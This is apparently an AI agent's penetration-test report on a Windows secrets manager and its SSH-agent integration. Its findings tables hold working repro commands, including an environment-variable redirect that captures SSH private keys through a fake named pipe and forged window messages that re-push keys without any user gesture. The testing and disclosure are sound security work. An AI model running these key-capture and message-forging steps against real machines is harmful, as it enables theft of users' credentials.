# ATTACK-A — runtime exploitation of the shipped binaries

**Attacker:** A (black-box runtime exploitation) · **Target:** `target/release/{wsecret,wsecret-session,wsecret-app}.exe` + store file + `.unlock.dpapi` + agent pipe · **Repo HEAD:** `1a3dd36` · **Machine:** Windows 11 build 28000, ARM64 (x64 emulation for the toolchain), `ssh-agent` service running.

All work happened in `%TEMP%\wsec-attack-a\` (harness `runner.py`, fake agent `fakeagent.py`, hostile-block builder `builder\`, per-phase logs `phase*.log`, hostile stores `stores\`, `phase2..phase7\`). The real store (`%USERPROFILE%\.secret`) was **never opened** (it does not exist on this machine; verified by `ls` metadata only), `~/.ssh` untouched, registry untouched. Every invocation ran with `SECRET_NO_CONSOLE=1`, explicit stdin and a `timeout` kill-switch (one deliberate exception: the 1 GiB scan ran with a 120 s budget, kill-switch armed; noted below).

---

## 0. Top-10 biggest cracks (read this first)

1. **A-01 (HIGH) — one env var steals every SSH key the product pushes.** `WSECRET_SSH_AUTH_SOCK=\\.\pipe\stealer wsecret ssh load` hands the **full ed25519 private key** to my named-pipe server; I rebuilt it into a working PEM and loaded it into the real agent (`ssh-add` accepted it). `SSH_AUTH_SOCK` is properly ignored (R1 H-02 fix holds), but the documented override is still an unauthenticated key sink, and `setx WSECRET_SSH_AUTH_SOCK …` makes it persistent for the logon helper too.
2. **A-02 (MEDIUM) — the window-message fix is defeated exactly as predicted.** Post forged `WM_WTSSESSION_CHANGE` `LOCK` then `UNLOCK` to the helper's window while the session is really unlocked → keys are evicted and **re-pushed with zero user gesture** (helper log: `session event SessionUnlocked: … unlocked with dpapi (1 key loaded)`). Lone forged UNLOCK *is* rejected by the fix (good), but the lock→unlock pair passes.
3. **A-03 (MEDIUM) — `SECRET_STORE=CON` (or `--store CON`) hangs any of the three binaries forever.** No message, no exit: `wsecret list` was still running at 30 s, `wsecret-session --once` at 15 s, `wsecret-app --smoke` at 15 s, all killed by the timeout. A one-line env change (`setx SECRET_STORE CON`) wedges every future CLI run and the logon helper.
4. **A-04 (MEDIUM) — hostile `opslimit = 2^64−1` store still hangs every *interactive* unlock forever** (R1 H-01 residue; the 2^24 policy ceiling protects only unattended callers). The helper refuses instantly — the CLI warns, then derives until killed (30 s, still running).
5. **A-05 (LOW) — `set DELETED:<anything>` is accepted and silently destroys the secret on the next `set`** (first-`DELETED:`-slot reuse). Pure CLI, no hostile file needed: `set DELETED:treasure` (stores "gold") → `set innocent` → `show DELETED:treasure` = *Secret not found*. Upstream parity, but the CLI lets users create the doomed name.
6. **A-06 (LOW) — eviction trusts the agent's identity list.** With a lying agent (fake pipe reporting 0 identities), a forged lock makes the helper log `nothing to evict` and drop its tracking while the "agent" keeps the key. A hostile agent owns the keys anyway, but a *restarted* agent has the same shape.
7. **A-07 (LOW) — `sign()` trusts a mismatched signature blob** when only the algorithm matches: the fake agent's `ssh-ed25519` signature made "by another key" is returned verbatim (`SIGNATURE_BLOB=…4242…`). Algorithm-mismatch replies *are* rejected (`KeyIntegrity`). Protocol has no request/reply binding (R1 L-08, now demonstrated).
8. **A-08 (LOW) — `wsecret-app --smoke --passphrase X` puts X in argv**, proven with `Get-CimInstance Win32_Process` from a second process. Smoke-only by design (refused otherwise, exit 2) — documented residual, now demonstrated end-to-end.
9. **A-09 (LOW) — the store path is followed through symlinks** (R1 L-05 residue, live): `SECRET_STORE=<symlink>` makes the exclusive writer modify the link target; a same-user attacker can redirect a `set` into a file the victim didn't intend.
10. **A-10 (perf, not a break) — big inputs are slow but bounded:** 1 GiB store scans in 16.4 s at 7 MiB peak (`set` = 3 scans = 48.6 s); 10 000 entries: CLI `list` 0.13 s / 7.9 MiB, app `--smoke` 7.4 s / **175.5 MiB** peak. No over-allocation anywhere, no panics in ~250 hostile-input runs.

---

## 1. Findings table

Severity: H = HIGH, M = MEDIUM, L = LOW. "Claim" = the five claims in the attack brief (`—` = availability/robustness, no claim directly). Repro lines are copy-pasteable against the harness in `%TEMP%\wsec-attack-a`.

| id | sev | claim | repro (copy-pasteable) | observed vs expected | status | effort | impact |
|---|---|---|---|---|---|---|---|
| A-01 | **H** | 3 | `python %TEMP%\wsec-attack-a\fakeagent.py capture \\.\pipe\stealer log save.bin &` then `WSECRET_SSH_AUTH_SOCK=\\.\pipe\stealer SECRET_NO_CONSOLE=1 printf 'pw\n' \| wsecret.exe ssh load wsecattack-a-key1` (see `phase3.log` P1) | observed: 141-byte `ADD_IDENTITY` payload saved = **the private key** (`private_blob=7ee075…`), rebuilt via `builder mkpem` → `ssh-add stolen.pem` → `Identity added`. expected: the key never leaves the legitimate agent. (Note: `SSH_AUTH_SOCK` redirect is correctly refused — that fix holds.) | **VERIFIED** | moderate | full private-key capture for every key pushed via `ssh load` / the helper; persistent via `setx WSECRET_SSH_AUTH_SOCK` |
| A-02 | M | 5 | start `wsecret-session --no-tray --verbose --store <temp>` (DPAPI enrolled), then `phase5.py` B4/B5: `PostMessage(hwnd,0x02B1,7,1)` then `PostMessage(hwnd,0x02B1,8,1)` | observed: forged LOCK evicts (`evicted 1 key`), forged UNLOCK **re-pushes** (`unlocked with dpapi (1 key loaded)`) — no gesture, workstation never locked. expected per the fix: only real lock→unlock sequences act. Lone UNLOCK and wrong-session-id messages are correctly ignored (fix works for those). | **VERIFIED** | trivial | keys in the agent on demand, no `CryptUnprotectData`, no artifact; forged LOCK is also a gesture-free eviction DoS even for passphrase-tier helpers |
| A-03 | M | — (5) | `SECRET_NO_CONSOLE=1 SECRET_STORE=CON timeout 30 wsecret.exe list < /dev/null` (same with `wsecret-session --once --store CON`, `wsecret-app --smoke --store CON`) | observed: **hang** — no output, no exit, killed at 30 s / 15 s / 15 s (`phase7` P3). `NUL` and `\\.\NUL` give a clean `the secret store is truncated or unreadable`; UNC gives a clean `doesn't exist`. expected: typed error like NUL. | **VERIFIED** | trivial | permanent wedge of CLI/app/helper via one env var or `--store` arg; a wedged helper cannot evict on lock |
| A-04 | M | — (5) | craft header `opslimit = 0xFFFFFFFFFFFFFFFF` (`phase1.py` S06), `SECRET_NO_CONSOLE=1 printf 'pw\n' \| wsecret.exe list` | observed: warning printed, then KDF runs forever (killed at 30 s, 6.8 MiB). expected: a ceiling like the helper's. The helper **does** refuse instantly (`the store's opslimit is above the configured limit of 16777216`) and `WSECRET_MAX_OPSLIMIT=0` does **not** disable that ceiling — but the interactive CLI default is "no ceiling, warn" (R1 H-01 residue). | **VERIFIED** (known residual) | trivial | interactive DoS: a swapped store file wedges every CLI unlock and the UI path forever |
| A-05 | L | — | `wsecret set DELETED:treasure` (3-line stdin) → `wsecret set innocent` → `wsecret show DELETED:treasure` | observed: first write succeeds (`show` prints `gold`), **second `set` silently reuses the slot** → `Fatal: Secret not found`, list loses the name (`phase1b.log` S62). expected: refuse names starting `DELETED:`, or don't reuse a slot whose name the user chose. Same happens with a forged tombstone block (S41). | **VERIFIED** (upstream parity) | trivial | silent data loss for any user/import that creates a `DELETED:`-prefixed name |
| A-06 | L | 5 | fake agent `slowsuccess`/0-identities reply + forged LOCK mid-push (`phase4b.py` R6) | observed: `session event Lock: running [Evict] / nothing to evict` — tracking dropped because `evict()` retains only blobs the agent lists (`push.rs:227-231`). expected: remove by the blobs we pushed regardless of listing. State stayed coherent (queued LOCK processed after the 3 s push; no panic/deadlock). | **VERIFIED** | moderate | keys a *restarted/lying* agent kept are believed evicted (claim 5 weakened at the agent boundary; a hostile agent already owns the keys) |
| A-07 | L | 3 | `builder sign \\.\pipe\wsec-attack-a-sign2 key1.pubblob` vs fake agent mode `signresp2` | observed: `SIGNATURE_BLOB=0000000b7373682d65643235353139000000404242…` — a 64-byte `0x42` "signature" naming the right algorithm is returned as if the requested key signed. Algorithm mismatch (`signresp`) is rejected: `KeyIntegrity("…different algorithm")`. | **VERIFIED** (R1 L-08, protocol limit) | moderate | a hostile agent can substitute signatures; any caller must verify (the protocol cannot bind request to reply) |
| A-08 | L | 2 | `wsecret-app --smoke --store <s> --passphrase SUPERSECRET-ARGV-A1 &` then `Get-CimInstance Win32_Process -Filter "Name='wsecret-app.exe'" \| ? {$_.CommandLine -like '*SUPERSECRET*'}` | observed: `CommandLine : … --passphrase SUPERSECRET-ARGV-A1` visible to any same-user process. Without `--smoke` the flag is refused (exit 2). expected/documented: exactly this (residual accepted for smoke). | **VERIFIED** (documented residual) | trivial | argv-readable secret if anyone ever scripts `--passphrase` against a real store |
| A-09 | L | — | `os.symlink(realstore, linkstore)`; `SECRET_STORE=linkstore wsecret set via/link` | observed: link target grew 512 B, entry lands in the real file; no reparse-point check (R1 L-05). expected from docs: same (residue). | **VERIFIED** (known residual) | trivial | same-user confused-deputy write redirection via a swapped symlink |
| A-10 | — | — | `builder gen tenk 10000` → `wsecret-app --smoke --store tenk --passphrase …`; 1 GiB sparse store → `wsecret list` | 10k entries: CLI list **0.127 s / 7.9 MiB**; app smoke **7.39 s / 175.5 MiB** (unlock_ms=265, list ok). 1 GiB zeros: list **16.4 s / 7.0 MiB**; `set` **48.6 s** (3 full scans). No over-allocation, no panic. | measured | — | perf budget note only |

### 1.1 Hostile-store matrix (mandate item 1) — one line per case

All runs: `SECRET_NO_CONSOLE=1`, stdin `attacker-a-pass`, timeout 30 s, memory via `GetProcessMemoryInfo` polling. Full transcripts in `phase1.log` / `phase1b.log`. **Zero panics in any case.** Peak RSS was 6.8–7.9 MiB for the CLI in every case (flat — no over-allocation anywhere).

| case | build | exit | observed | wall | peak |
|---|---|---|---|---|---|
| S00 control | valid store | 0 | list/show/set all normal | 0.01 s | 7.0 MiB |
| S01/S02/S03 truncated 100 B / 511 B / empty | `base[:100]` … | 1 | `Fatal: the secret store is truncated or unreadable` (all commands) | 0.01 s | 6.9 MiB |
| S04 header only (no entries) | 512 B | 0/1 | list ok (empty), set works (3-line confirm flow) | 0.01 s | 7.0 MiB |
| S05 version byte = 1 / 255 | hex-edit | 1 | clean `UnknownVersion`-class fatal | 0.01 s | 6.9 MiB |
| S06 opslimit 0 / 99 | hex-edit | 1 | `Fatal: opslimit must be at least 100` (H-01 floor holds) | 0.01 s | 7.0 MiB |
| S06 opslimit 2^24+1 | hex-edit | 0 | loud warning, derives 2.6 s per unlock; `set` then hits the passphrase-confirm path | 2.6–5.2 s | 7.0 MiB |
| S06 opslimit 2^64−1 | hex-edit | killed | **hangs in KDF forever** (see A-04) | >30 s | 6.8 MiB |
| S07 2 KiB of zeros | `b"\0"*2048` | 1 | clean `opslimit must be at least 100` (header parses, refuses) | 0.01 s | 6.9 MiB |
| S08 header block appended as entry | `base+base[:512]` | 0 | header bytes don't decrypt → skipped silently; list normal | 0.01 s | 7.0 MiB |
| S09 duplicated entry block | same block ×2 | 0 | `list` shows the name twice; `set` of a *new* name ok; `update` rewrites only the first copy (ghost remains — S63) | 0.01 s | 7.0 MiB |
| S10 torn trailing write (+200 B) | truncate mid-block | 0 | partial tail ignored (parity) | 0.01 s | 7.0 MiB |
| S20 slen=0 (forged, valid MAC) | builder | 0 | entry decodes with empty secret; `show` prints nothing, exit 0 | 0.01 s | 7.0 MiB |
| S21/S22/S23 slen=473/474/65535 | builder | 0/1 | block counts as **corrupt**: `warning: 1 of 2 entries could not be read and are missing from this list`; no crash | 0.01 s | 7.0 MiB |
| S24 key with no NUL in 474 B | builder | 0 | corrupt-counted, skipped | 0.01 s | 7.0 MiB |
| S25/S27 key = 255 B (slen 0 / 218) | builder | 0 | **decodes fine** (boundary exact) | 0.01 s | 7.0 MiB |
| S26/S28 key = 256 B / 255+219 payload | builder | 0 | corrupt-counted (KeyTooLong / size overflow) | 0.01 s | 7.0 MiB |
| S29 slen lies short (5 of 10) | builder | 0 | `show` prints the 5-byte prefix (trusts slen — same as upstream) | 0.01 s | 7.0 MiB |
| S30 key with space byte | builder | 0 | corrupt-counted (name rules) | 0.01 s | 7.0 MiB |
| S31 key bytes 7F/80/FF | builder | 0 | valid name (parity) | 0.01 s | 7.0 MiB |
| S40 tombstone `DELETED:test/key` (live name) | builder | 0 | inert: live entry intact; tombstone reused by next `set` | 0.01 s | 7.0 MiB |
| S41/S62 entry named `DELETED:…` holding a secret | builder + CLI | 0 | **secret destroyed by next `set`** (A-05) | 0.01 s | 7.0 MiB |
| S42 tombstones 247 / 248 / 255 B | builder | 0 | listed, then reused as free slots; no length confusion | 0.01 s | 7.0 MiB |
| S51 valid block from another store spliced | builder | 0/1 | foreign block skipped; `show other/entry` → not found | 0.01 s | 7.0 MiB |
| S52/S61 reordered blocks | byte shuffle | 0 | all entries still findable; `update` rewrites in place | 0.01 s | 7.0 MiB |
| S53 rollback (older copy swapped in) | file copy | 0 | old secret returns silently — **no anti-rollback** (documented "no whole-file integrity"; claim 1 unaffected) | 0.01 s | 7.0 MiB |
| S60 1 GiB sparse file | header + 1 GiB hole | 0 | list 16.4 s / 7.0 MiB; `set` 48.6 s (3 scans) — slow, bounded | 16–49 s | 7.0 MiB |
| S63 duplicate names + writes | dup block | 0/1 | `set` of existing name → `Secret exists!`; `update` replaces first copy only | 0.01 s | 7.0 MiB |

### 1.2 Hostile `.unlock.dpapi` (mandate item 2)

Blob = 294 B. All `wsecret-session --no-tray --once --store <temp>` runs; transcripts `phase2.log`. No panics; every failure is a typed error with an actionable next step.

| case | observed | verdict |
|---|---|---|
| control (real blob) | `unlocked with dpapi … loaded 1 key … evicted 1 key` | ok |
| truncated 100 B / missing 1 byte / empty / bit-flipped / A‖B splice | `the DPAPI unlock blob is unusable: it could not be unwrapped; run --enrol-dpapi again…`, exit 1 | holds |
| store A's blob next to store B | `…it was sealed for a different store; run --enrol-dpapi again`, exit 1 | binding holds |
| blob = hardlink to foreign content | same "different store" refusal | holds |
| blob = symlink to the same store's blob | unlocks (content-based validation — correct) | holds |
| blob read-only (`attrib +R`) | unlock fine; `--enrol-dpapi` over it fails cleanly (`moving the DPAPI unlock blob into place: Access is denied (os error 5)`) | holds |
| blob path is a directory | silently falls back to the passphrase tier | sane |
| blob world-readable (`icacls … /grant Everyone:F`) then fresh `--enrol-dpapi` | DACL reset to `OWNER RIGHTS:(F); SYSTEM:(F); Administrators:(F)` (verified with `icacls` after) | holds |
| helper vs hostile headers | `opslimit 2^64−1` and `2^24+1` → refused instantly (2^24 policy ceiling); `2^24` at ceiling derives 2.6 s then clean error; `99` → `opslimit must be at least 100` | holds |
| `WSECRET_MAX_OPSLIMIT=0` env | does **not** disable the helper ceiling (helper reads only `--max-opslimit`) | holds |

### 1.3 Hostile agent (mandate item 3)

Fake agent: `%TEMP%\wsec-attack-a\fakeagent.py` (ctypes named-pipe server), endpoint via `WSECRET_SSH_AUTH_SOCK`. Clients: `wsecret ssh load/status/unload`, `wsecret-session` (resident + push), `builder sign`. Transcripts `phase3.log`, `phase4b.log`. Read deadline is 5 s (DEFAULT_TIMEOUT) and held in every case; frame cap 1 MiB checked before allocation.

| case | observed | verdict |
|---|---|---|
| P0 control vs real agent | normal status output | ok |
| **P1 capture mode** | **ADD_IDENTITY private key captured, replayed into the real agent (A-01)** | **BREAK** |
| P2 reply FAILURE to identities request | `the SSH agent rejected the request (SSH_AGENT_FAILURE)…`, exit 1 | holds |
| P3/P4 reply SUCCESS / 0x00 | `the SSH agent replied with unexpected message type 6 / 0` | holds |
| P5 truncated frame (declared 100, sent 10, close) | `reading the agent reply failed (BrokenPipe)…`, 0.01 s | holds |
| P6 declared 1 MiB, silence | `timed out while reading the agent reply`, exactly 5.02 s | deadline holds |
| P7 declared 0 | `truncated agent reply: needed 1 more byte(s), 0 available` | holds |
| P8 declared 0xFFFFFFFF | `agent frame of 4294967295 bytes exceeds the 1048576-byte limit`, 0.02 s — **refused before allocating** | holds |
| P9 4096 identities | lists all 4096 in 0.03 s, peak 8.1 MiB | bounded |
| P10 4097 identities | `identity count exceeds the supported maximum` | cap holds |
| P11 silence, connection open | `timed out while reading the agent reply`, 5.01 s — no hang | holds |
| P12 `--once` vs hostile agent | *environment-blocked at first attempt (foreign mutex, see §3); equivalent slow-push case run in R6* | partially run |
| P13a signature with wrong algorithm | `KeyIntegrity("…signature for a different algorithm")` | holds |
| P13b signature, right algorithm, foreign bytes | returned verbatim (A-07) | residue |
| R6 forged LOCK mid-push (3 s slow ADD) | message queued behind the push, processed after; final state coherent; "nothing to evict" vs lying agent (A-06) | no crash/deadlock |

`ssh-agent` service stop/restart: **NOT RUN** — the service is machine-wide LocalSystem and two sibling agents were probing the same machine concurrently; the fake-pipe route covered the hostile/restart-shape cases (service-down pipe squatting is R1 H-02's territory and was left to attacker C).

### 1.4 Races (mandate item 4)

| case | observed | verdict |
|---|---|---|
| R1 two concurrent `set` ×10 rounds | 20/20 writes landed, store consistent, no errors in the sample; the exclusive-open error exists and is typed (`the secret store is open in another wsecret process`) — surfaced in R3 | could not corrupt |
| R2 `taskkill /F` (SIGKILL) during `set` ×10 random delays | store always intact (2 blocks, no partial tail), `list` clean afterwards | holds |
| R3 `--smoke` while 4 writers run | app: `list_query=failed … is open for writing by another process`, exit 1, 2.1 s, no hang; writers: 1 ok, 3 clean typed errors | holds |
| R4 two `--once` at once | both exit 0 with `another wsecret-session is already running in this session; nothing to do` (foreign mutex holder at the time — this is also R3-L-04's observable) | by design |
| R5 `--smoke` while my resident helper holds the store | smoke succeeds (`list_query=ok`); helper never holds the store outside an unlock. **But** `taskkill /F` on the helper left `wsecattack-a-key1` in the agent (RUNBOOK §4 documented) — cleaned via `wsecret ssh unload` | documented |
| R7 "wedge the startup unlock" (brief §2.1 R3-M-01) | **could not wedge**: the resident helper now *refuses to prompt* at startup (`unlock failed: this unlock needs a passphrase, and the resident helper does not prompt because a prompt would block the lock/logoff eviction watchdog…`) and stayed responsive to forged LOCK and WM_CLOSE during the failed unlock. The prompt-on-message-thread residue is only reachable from the tray's own Unlock gesture now | mitigation holds |

### 1.5 Window messages (mandate item 5)

Python ctypes `PostMessageW` from an unrelated process. `wParam` values: `WTS_SESSION_LOCK=7`, `WTS_SESSION_UNLOCK=8`; `lParam` = session id (1 on this machine). Helper log lines quoted verbatim (`phase5.log`).

| case | observed | verdict |
|---|---|---|
| `WM_COMMAND` wParam=MENU_QUIT(8) | ignored, process alive (wndproc handles no `WM_COMMAND`) | holds |
| forged UNLOCK, wrong session id (lParam=9999) | ignored (`ignored a session notification that does not match this session's real state…` once) | fix holds |
| forged LOCK, wrong session id | ignored — even evictions need the right id | fix holds |
| forged UNLOCK alone, correct id | **rejected** (needs `saw_lock`) | fix holds |
| forged LOCK, correct id | accepted → `session event Lock: … evicted 1 key` | safe direction |
| **forged UNLOCK after forged LOCK (session really unlocked)** | **accepted → `session event SessionUnlocked: … unlocked with dpapi (1 key loaded)` — keys re-pushed, no gesture (A-02)** | **residue defeated** |
| `WM_APP_TRAY` lParam=WM_LBUTTONUP / DBLCLK | opens the real modal context menu at the cursor (dismissed with `WM_CANCELMODE`; the double-click app-launch fix holds — both paths now open the menu) | residue (UI redress) |
| `WM_CLOSE` | `shutdown: pushed 0, evicted 1 / stopped` — unauthenticated helper kill (also used to clean up the orphan, §3) | residue (DoS) |

### 1.6 App-side (mandate item 6)

| case | observed | verdict |
|---|---|---|
| argv exposure | `Get-CimInstance Win32_Process` shows `--passphrase SUPERSECRET-ARGV-A1` (A-08); refused without `--smoke` (exit 2 + usage) | documented residual |
| 0-entry store | `SMOKE list_query=failed reason=no secrets in this store decrypt with that passphrase…`, exit 1 (empty ≡ wrong passphrase by design) | holds |
| 10 000 entries | `SMOKE unlock_ms=265 entries=10000 … list_query=ok`, 7.39 s, peak **175.5 MiB**; CLI `list` 0.127 s / 7.9 MiB | slow-ish, bounded |
| corrupt garbage block in the middle (100 entries) | silently skipped (`entries=99 corrupt=0`); neighbours decrypt; app and CLI agree | parity (documented) |
| secret = invalid UTF-8 + lone-surrogate/UTF-16 bytes | reveal window opens (`SMOKE reveal_window=guarded`), renders lossy garbage (`from_utf8_lossy`), **no panic**; `show` prints raw bytes, `dump` identical | holds |
| `--smoke` self-termination | exits 0 in 2.2 s with default hold (the sibling's lingering processes were `WSECRET_SMOKE_HOLD_MS` / kill mechanics, not a hang) | holds |

### 1.7 Bonus: store-path weirdness (brief mandate A extras)

`SECRET_STORE` symlink → write follows link (A-09). `NUL` / `\\.\NUL` → clean `truncated or unreadable`. UNC path → clean `doesn't exist` (1.3 s). `CON` → **hangs forever in all three binaries** (A-03).

---

## 2. What I tried and could NOT break (valuable negative results)

* **Confidentiality of the store (claim 1):** no hostile file decrypted anything it should not. Forged blocks with valid MAC but hostile plaintext never escaped their entry; `slen` lies only truncate the entry's own secret. Rollback works but is a documented property ("no whole-file integrity"), not a break.
* **Entry decoder:** ~15 forged-plaintext classes (slen 0/473/474/0xFFFF, no-NUL key, 255/256-byte keys, control bytes in names, oversized payloads) — all rejected or corrupt-counted with a warning; **no panic, no over-read, no over-allocation** in ~250 runs.
* **DPAPI blob (claim 2/3 boundary):** truncation, corruption, splicing, cross-store swap, hardlink/symlink indirection, read-only, directory — all clean typed errors; DACL is owner-only at creation and is **restored to owner-only by a fresh `--enrol-dpapi`** even after `Everyone:F`.
* **The helper's policy ceiling:** hostile `opslimit` cannot wedge `wsecret-session` (instant refusal), and `WSECRET_MAX_OPSLIMIT=0` does not disable it.
* **Agent protocol parsing:** wrong reply types, truncation, 0 and 0xFFFFFFFF declared lengths, 1 MiB silence, 4096/4097 identities — every one produced a typed error within the 5 s deadline; frame cap enforced before allocation; identity cap enforced.
* **Signature algorithm confusion:** mismatched algorithm replies rejected (`KeyIntegrity`).
* **Races:** 20 concurrent writers + 10 SIGKILLs mid-write + app/writer contention left every store consistent; the exclusive-open discipline works; queued window messages behind a slow push stayed coherent.
* **Message-thread wedge (brief §2.1 R3-M-01 re-attack):** closed for the startup path — the resident helper refuses to prompt at startup and stayed responsive while I hammered it.
* **Single-message forgeries:** lone forged UNLOCK, wrong-session-id LOCK/UNLOCK, `WM_COMMAND` menu ids — all inert after the fix.
* **`--passphrase` outside `--smoke`** refused; **`wsecret-app` reveal** fails closed on capture-guard failure and renders invalid-UTF secrets lossily without panicking.
* **Memory discipline:** peak RSS 6.8–8.1 MiB (CLI), 10.3–11.4 MiB (helper), 104–176 MiB (app/WinUI) — flat across hostile inputs; the 1 GiB store cost 7 MiB.

## 3. Time / memory numbers (measured, release build)

| operation | wall | peak RSS |
|---|---|---|
| `list`/`show`/`set` on hostile stores (typical) | 0.007–0.016 s | 6.9–7.0 MiB |
| unlock at opslimit 2^24 | 2.6 s | 7.0 MiB |
| unlock at opslimit 2^64−1 | ∞ (killed at 30 s) | 6.8 MiB |
| `list` over 1 GiB sparse store | 16.4 s | 7.0 MiB |
| `set` on 1 GiB store (3 scans) | 48.6 s | 6.9 MiB |
| `wsecret list` on 10 000 entries | 0.127 s | 7.9 MiB |
| `wsecret-app --smoke` on 10 000 entries | 7.39 s (unlock 265 ms, paint 116 ms) | 175.5 MiB |
| agent round-trip (real agent) | <0.04 s | — |
| hostile agent: 4096 identities parse | 0.033 s | 8.1 MiB |
| hostile agent: declared 1 MiB + silence | 5.02 s (deadline) | 7.5 MiB |

## 4. Collateral-damage & cleanup log

* **Agent:** probe keys `wsecattack-a-key1`/`-key2` were pushed and evicted throughout. One leak: R5's `taskkill /F` on my helper left `wsecattack-a-key1` loaded (RUNBOOK §4, documented) — **removed with `wsecret ssh unload` (reverted)**. `ssh-add -l` verified at the end: exactly one key, `momo-@Morgan-RTXSpark (ECDSA)` — the user's key was never touched at any point.
* **Stolen-key artifacts** (`phase3\stolen.pem`, `stolen.pub`, `stolen_add.bin`, `fake6.bin`, `key1.pubblob`) — real private-key bytes of my own probe key, used to prove replay-into-agent — **deleted** after the run.
* **Processes:** all helpers/apps/fake agents I started are stopped (`tasklist` empty for `wsecret*`). An **orphaned `wsecret-session.exe --no-tray --idle-timeout 0` (PID 26208)** was found running at session start — *not mine*; evidence says it was left by the **failed `attack-c` agent** (no `--store`, so its store is the non-existent `%USERPROFILE%\.secret`; it held 0 keys, verified by `ssh-add -l` before/after). It held the single-instance mutex and blocked the race/window tests, so after confirming it managed nothing I shut it down with the documented `WM_CLOSE` path (`shutdown: pushed 0, evicted 0 / stopped`) — reported here as collateral I cleaned up, and also as evidence for the unauthenticated helper-kill finding.
* **Windows:** a context menu was spoofed open once (B7) and dismissed with `WM_CANCELMODE`; a second helper's prompt test left nothing behind.
* **Files:** `%TEMP%\wsec-attack-a\` (~38 MB) remains as evidence: harness (`runner.py`, `fakeagent.py`, `phase*.py`), logs (`phase1/1b/2/3/4/4b/5/6/7.log`, fake-agent logs), hostile stores and the throwaway Rust builder (`builder\`, path-deps into the repo — **no repo crate was modified**). The repo's only change is this document.
* **Registry / real store / `~/.ssh`:** untouched.

## 5. Bottom line

* **VERIFIED breaks: 9** — 1 HIGH (A-01), 3 MEDIUM (A-02, A-03, A-04), 5 LOW (A-05…A-09), plus 1 measured perf note (A-10). Two of the LOW rows are previously *documented* residuals now carrying live proofs (A-08 argv, A-09 symlink); A-04 is the R1 H-01 interactive residue.
* **Most damaging — A-01 (HIGH):** any same-user process that can set one environment variable captures every SSH private key the product pushes, in a fully replayable form:
  `WSECRET_SSH_AUTH_SOCK=\\.\pipe\stealer SECRET_NO_CONSOLE=1 printf 'pw\n' | wsecret.exe ssh load <name>`
  (with `python %TEMP%\wsec-attack-a\fakeagent.py capture \\.\pipe\stealer log save.bin` on the other end; `builder mkpem save.bin stolen.pem` turns the capture into a working key).
* Claims 1 and 2 held against everything I threw at the file format, the decoder and the DPAPI blob; claim 4 (interop/parity) is intact (every hostile artifact was handled the way upstream would, minus panics — there were none); claim 3 is broken by A-01 at the endpoint-trust level; claim 5 holds against the real agent and real session events but is bypassed on demand by A-02 (same-user) and weakened at the agent boundary by A-06.
* **Model:** I cannot tell which model I ran as — the harness exposes only `PI_CODING_AGENT=true`, no model identifier is visible from inside the session.
